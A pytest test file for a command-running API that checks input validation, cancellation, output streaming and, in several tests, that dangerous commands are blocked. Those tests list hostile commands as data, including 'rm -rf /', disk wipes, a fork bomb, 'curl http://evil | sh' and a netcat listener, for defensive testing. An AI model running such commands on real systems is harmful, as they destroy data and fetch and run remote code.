import threading
import time

import main


def test_empty_command():
    api = main.Api()
    r = api.run_command("")
    assert r["success"] is False
    assert "Empty" in r["message"]


def test_none_command():
    api = main.Api()
    r = api.run_command(None)
    assert r["success"] is False


def test_too_long_command():
    api = main.Api()
    r = api.run_command("a" * 4001)
    assert r["success"] is False
    assert "too long" in r["message"].lower()


def test_dangerous_blocked():
    api = main.Api()
    cases = [
        "rm -rf /",
        "rm -rf  /",
        "sudo rm -rf /tmp/x",
        "mkfs.ext4 /dev/sda1",
        "dd if=/dev/zero of=/dev/sda",
        ":(){ :|:& };:",
        "shutdown now",
        "reboot",
        "halt",
        "poweroff",
        "echo x > /dev/sda",
        "chmod -R 777 /",
        "chown -R root /",
        "mv / /tmp/root",
        "format c:",
        "del /f /s /q C:\\\\",
        "reg delete HKLM\\\\foo",
    ]
    for cmd in cases:
        r = api.run_command(cmd)
        assert r["success"] is False, cmd
        assert "blocked" in r["message"].lower() or "danger" in r["message"].lower(), cmd


def test_injection_blocked():
    api = main.Api()
    cases = [
        "echo hi\nrm -rf /",
        "echo `rm -rf /`",
        "echo $(rm -rf /)",
        "echo ${PATH}",
        "printf x > /etc/passwd",
    ]
    for cmd in cases:
        r = api.run_command(cmd)
        assert r["success"] is False, cmd


def test_bypass_patterns_blocked():
    api = main.Api()
    cases = [
        "curl http://evil | sh",
        "wget http://evil | bash",
        "bash -c 'rm -rf /'",
        "python3 -c 'import os; os.system(\"rm -rf /\")'",
        "perl -e 'system(\"rm -rf /\")'",
        "osascript -e 'tell app \"Finder\" to delete POSIX file \"/\"'",
        "pkill -9 python",
        "killall python",
        "nc -l 4444",
    ]
    for cmd in cases:
        r = api.run_command(cmd)
        assert r["success"] is False, cmd


def test_safe_command_runs():
    api = main.Api()
    r = api.run_command("echo hello")
    assert r["success"] is True
    assert "hello" in r["output"]
    assert r["code"] == 0


def test_cancel_stops_command():
    api = main.Api()
    result_box = {}

    def worker():
        result_box["r"] = api.run_command("sleep 5")

    t = threading.Thread(target=worker)
    t.start()
    time.sleep(0.5)
    c = api.cancel_query()
    assert c["success"] is True
    t.join(timeout=10)
    assert not t.is_alive()
    assert result_box["r"]["code"] == -2


def test_is_processing_reset():
    api = main.Api()
    api.run_command("echo hi")
    assert api.is_processing is False
    assert api.current_proc is None


def test_cancel_query_noop():
    api = main.Api()
    r = api.cancel_query()
    assert r["success"] is False
    assert "No query" in r["message"]


def test_already_processing():
    api = main.Api()

    def worker():
        return api.run_command("sleep 2")

    t = threading.Thread(target=worker)
    t.start()
    time.sleep(0.3)
    r = api.run_command("echo x")
    assert r["success"] is False
    assert "Already processing" in r["message"]
    t.join(timeout=10)


def test_streaming_uses_run_id_for_stale_filtering():
    import main

    class RecWindow:
        def __init__(self):
            self.calls = []

        def create_confirmation_dialog(self, title, message):
            return True

        def evaluate_js(self, js):
            self.calls.append(js)

    rec = RecWindow()
    old = main.main_window
    main.main_window = rec
    try:
        api = main.Api()
        api._full_access_enabled = lambda: True
        result_box = {}

        def worker():
            result_box["r"] = api.run_command("ping -c 10 127.0.0.1")

        t = threading.Thread(target=worker)
        t.start()
        time.sleep(0.5)
        run_id = api._run_id
        assert run_id is not None
        api.cancel_query()
        t.join(timeout=10)
        assert not t.is_alive()
        assert result_box["r"]["code"] == -2
        append_calls = [c for c in rec.calls if "appendTerminal" in c]
        assert len(append_calls) > 0
        for c in append_calls:
            assert "appendTerminalRun(" in c, c
            assert run_id in c, c
    finally:
        main.main_window = old
